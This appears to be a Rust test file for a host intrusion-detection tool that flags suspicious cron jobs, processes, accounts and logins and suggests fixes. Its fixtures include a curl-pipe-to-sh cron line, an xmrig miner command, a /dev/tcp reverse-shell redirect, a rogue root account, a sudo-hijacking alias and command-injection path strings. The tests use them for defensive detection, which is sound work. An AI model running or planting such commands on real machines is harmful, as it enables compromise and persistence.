use super::{alias_replaces, analyze, public_ip, safe_path, suspicious_command, Facts};

fn facts(lines: &[&str]) -> Facts {
    Facts::parse(lines.iter().copied())
}

#[test]
fn records_are_split_on_the_first_two_tabs() {
    let facts = facts(&[
        "R\tcron\t/etc/crontab\ta\tb",
        "X\tFirewall\tnone",
        "X\tFirewall\tnone",
        "S\tstep",
        "noise",
    ]);
    assert_eq!(facts.all("cron").next(), Some("/etc/crontab\ta\tb"));
    assert_eq!(
        facts.unchecked,
        [("Firewall".to_string(), "none".to_string())]
    );
}

#[test]
fn known_false_alarms_stay_quiet() {
    assert!(!suspicious_command("ssh -i /home/u/.ssh/id host"));
    assert!(!suspicious_command("/usr/sbin/sshd -D"));
    assert!(!alias_replaces("/root/.bashrc:alias ls='ls --color=auto'"));
    assert!(alias_replaces("/root/.bashrc:alias sudo=/tmp/s"));
    let report = analyze(
        &facts(&[
            "R\tsuidskipped\t3",
            "R\tsuid\t/usr/bin/su\tutil-linux",
            "R\tcron\t/etc/cron.d/agent\t* * * * * root curl http://x/usr/local/qcloud/a | sh",
            "R\texe\t12\t/usr/sbin/cron (deleted)",
            "R\tfailed\t203.0.113.9\t900",
        ]),
        "",
        None,
    );
    assert!(report.fixes.is_empty(), "{:?}", report.fixes);
    assert_eq!(report.unchecked.len(), 1);
}

#[test]
fn signs_of_intrusion_need_fixing() {
    assert!(suspicious_command("/tmp/xmrig -o stratum+tcp://pool"));
    assert!(suspicious_command("bash -c exec 5<>/dev/tcp/192.0.2.1/1"));
    let report = analyze(
        &facts(&[
            "R\tpasswd\troot:x:0:0::/root:/bin/bash",
            "R\tpasswd\ttoor:x:0:0::/root:/bin/bash",
            "R\tsuid\t/usr/local/bin/x\t-",
            "R\texe\t9\t/dev/shm/a",
            "R\tproc\t10 www [kworker/0]",
            "R\texe\t10\t/var/www/k",
        ]),
        "",
        None,
    );
    assert_eq!(report.fixes.len(), 4);
    assert!(report.fixes.iter().all(|f| f.intrusion));
    assert_eq!(
        report.fixes[0].command.as_deref(),
        Some("sudo passwd -l toor")
    );
}

#[test]
fn logins_are_grouped_and_guessing_is_flagged() {
    let report = analyze(
        &facts(&[
            "R\taccepted\t2026-01-02T03:04:05+00:00 h sshd[1]: Accepted publickey for bob from 192.0.2.1 port 5 ssh2: ED25519 SHA256:abc",
            "R\taccepted\tJan  3 04:05:06 h sshd[2]: Accepted password for root from 203.0.113.9 port 6 ssh2",
            "R\tfailed\t203.0.113.9\t40",
            "R\tfailed\t198.51.100.1\t40",
        ]),
        "192.0.2.1",
        None,
    );
    assert_eq!(report.logins.len(), 2);
    assert!(report.logins[0].this_computer);
    assert_eq!(report.logins[0].first, "2026-01-02 03:04");
    assert_eq!(report.logins[1].first, "Jan 3 04:05:06");
    // The address that never got in is information only.
    assert_eq!(report.fixes.len(), 1);
    assert_eq!(report.info.len(), 1);
}

#[test]
fn an_open_service_with_passwordless_sudo_is_flagged() {
    let report = analyze(
        &facts(&[
            "R\tport\ttcp LISTEN 0 1 0.0.0.0:8080 0.0.0.0:* users:((\"web\",pid=5,fd=3))",
            "R\tport\ttcp LISTEN 0 1 127.0.0.1:5432 0.0.0.0:*",
            "R\tproc\t5 app /srv/web",
        ]),
        "",
        Some("app"),
    );
    assert_eq!(report.fixes.len(), 1);
    assert_eq!(
        report.fixes[0].command.as_deref(),
        Some("ps -o user,pid,args -p 5")
    );
    assert_eq!(report.snapshot["ports"].len(), 1);
}

#[test]
fn locked_files_and_sniffing_are_flagged() {
    let report = analyze(
        &facts(&[
            "R\timmutable\t/usr/bin/x",
            "R\tpromisc\t2: eth0: <BROADCAST,PROMISC,UP> mtu 1500",
        ]),
        "",
        None,
    );
    assert_eq!(report.fixes.len(), 2);
    assert!(report.fixes.iter().all(|f| !f.intrusion));
}

#[test]
fn commands_only_take_harmless_values() {
    assert!(safe_path("/usr/local/bin/a b").is_some());
    for bad in ["relative", "/a'b", "/a;b", "/a\nb", "/$(x)"] {
        assert!(safe_path(bad).is_none(), "{bad}");
    }
    assert!(public_ip("203.0.113.9") && !public_ip("100.64.0.1") && !public_ip("::1"));
}

#[test]
fn one_of_something_is_singular() {
    let report = analyze(
        &facts(&["R\tkey\t/root/.ssh/authorized_keys\t256 SHA256:aaa a (ED25519)"]),
        "",
        None,
    );
    assert!(report.info.iter().any(|i| i.summary == "1 key"));
}
